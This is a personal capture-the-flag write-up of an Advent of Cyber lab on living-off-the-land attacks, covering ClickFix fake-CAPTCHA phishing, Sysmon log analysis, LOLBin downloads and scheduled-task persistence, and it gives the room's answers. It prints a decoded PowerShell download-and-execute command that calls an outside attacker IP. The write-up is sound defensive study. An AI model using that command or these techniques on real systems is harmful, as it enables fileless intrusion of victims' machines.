# 🎄 Advent of Cyber 2026 — Day 18: Homemade

**Category:** Living Off the Land (LOTL) / Sysmon Log Analysis / Threat Detection
**Difficulty:** Medium
**Date Completed:** December 18, 2026
**Time Spent:** ~40 mins
**Room Link:** [Advent of Cyber 2026](https://tryhackme.com/room/adventofcyber2026)

---

## 🎯 Room Overview

An EDR alert fires for unusual outbound traffic from workstation `WAREVILLE-DSKTP-007` (user: Marge Reeves, control-room technician) — but **zero antivirus alerts** preceded it. As McSkidy, I walked backward through Sysmon logs to reconstruct how the GET Bandits compromised the host **without dropping custom malware on disk**, using only trusted Windows binaries (LOLBins).

---

## 🧠 Key Concepts Learned

### 1. What is Living Off the Land (LOTL)?

- Attackers use **legitimate, pre-installed, Microsoft-signed OS tools** (LOLBins) instead of custom malware.
- Why it evades defenses:
  - Digitally signed by Microsoft/trusted vendors → looks legitimate.
  - Traditional AV is signature-based → looks for known-bad, not known-good abused.
  - Blends into normal admin noise (`PowerShell`, `CMD`, `Scheduled Tasks`, `certutil`, `rundll32`).
  - Less forensic residue — fileless/memory-only attacks.
- **Detection shift:** From *"is this file bad?"* → *"is a normal tool being used in an abnormal way?"*
- **Reference project:** **LOLBAS** (Windows) | **GTFOBins** (Unix/Linux).

### 2. ClickFix — Fake CAPTCHA Social Engineering

- Target receives phishing email → fake "Winter Paid Leave" portal → fake CAPTCHA ("Verify you are human").
- Clicking doesn't verify — JS silently copies a **PowerShell command to the clipboard**.
- Page then says "Additional verification required" → victim pastes into **Win + R (Run dialog)** and executes it themselves.
- No exploit, no malicious attachment → mail gateway & AV see nothing malicious.
- Marge ran as **Administrator** → payload executes in that context.

### 3. Sysmon Event IDs Used

| Event ID | Meaning |
| :--- | :--- |
| **1** | Process Creation |
| **3** | Network Connection |
| **11** | File Created |

### 4. Suspicious PowerShell Signals (Task 3)

| Signal | Why it matters |
| :--- | :--- |
| `explorer.exe → powershell.exe` | Common legitimate parent, but here = pasted command via Win+R |
| `-EncodedCommand` / `-enc` / `-ec` | Obfuscates commands from log review |
| `-w hidden`, `-nop` | Hides window, silent execution |
| `IEX (...).DownloadString(...)` | **Fileless** download-and-execute — code never lands on disk |

### 5. LOLBins for Downloading (Task 4)

- **certutil.exe** (`-urlcache`) — certificate tool abused to download files.
- Alternatives: **bitsadmin.exe**, **curl.exe**, **mshta.exe** (fetches & executes content from URL).

### 6. Persistence via Scheduled Task (Task 5)

- `schtasks.exe` creates a task disguised as a Windows Update job.
- Task runs at **user logon** in **`SYSTEM`** context → survives reboot & cleanup.
- Scheduled tasks are normal admin tools → blend into baseline noise.

---

## 🕵️ Practical Answers

### Task 2 — Living Off the Land

- **Q:** Project that catalogs Windows LOLBins? → **`LOLBAS`**

### Task 3 — From Phishing to LOTL Execution

- **Q:** Parent process of `powershell.exe` in Sysmon log? → **`explorer.exe`**
- **Q:** Decoded Base64 URL the script downloads from? → **`http://179.197.236.7/update.ps1`**
- **Q:** PowerShell command used to run downloaded script in memory? → **`IEX`** (Invoke-Expression)

**Decoded command:**

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
